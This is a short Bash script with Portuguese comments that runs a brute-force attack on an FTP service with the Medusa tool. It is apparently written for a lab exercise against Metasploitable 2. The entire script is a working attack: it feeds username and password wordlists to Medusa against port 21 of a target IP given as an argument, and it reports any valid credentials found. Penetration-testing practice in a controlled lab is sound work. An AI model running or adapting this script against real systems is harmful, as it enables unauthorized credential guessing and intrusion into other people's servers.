#!/usr/bin/env bash
# =============================================================
# Ataque de força bruta em FTP com Medusa
# Uso: ./ftp_bruteforce.sh <IP_ALVO>
# Ambiente: laboratório controlado (Metasploitable 2)
# =============================================================

set -euo pipefail

ALVO="${1:-192.168.56.102}"      # IP padrão do Metasploitable 2 (ajuste conforme sua rede)
USERS="../wordlists/users.txt"
PASS="../wordlists/passwords.txt"

echo "[*] Alvo:        $ALVO"
echo "[*] Serviço:     FTP (porta 21)"
echo "[*] Usuários:    $USERS"
echo "[*] Senhas:      $PASS"
echo "[*] Iniciando ataque de força bruta..."
echo

# -h host | -U lista de usuários | -P lista de senhas
# -M módulo do serviço | -t threads | -f para no primeiro sucesso por host
medusa -h "$ALVO" -U "$USERS" -P "$PASS" -M ftp -t 4 -f

echo
echo "[*] Ataque finalizado. Credenciais válidas marcadas como [SUCCESS] acima."
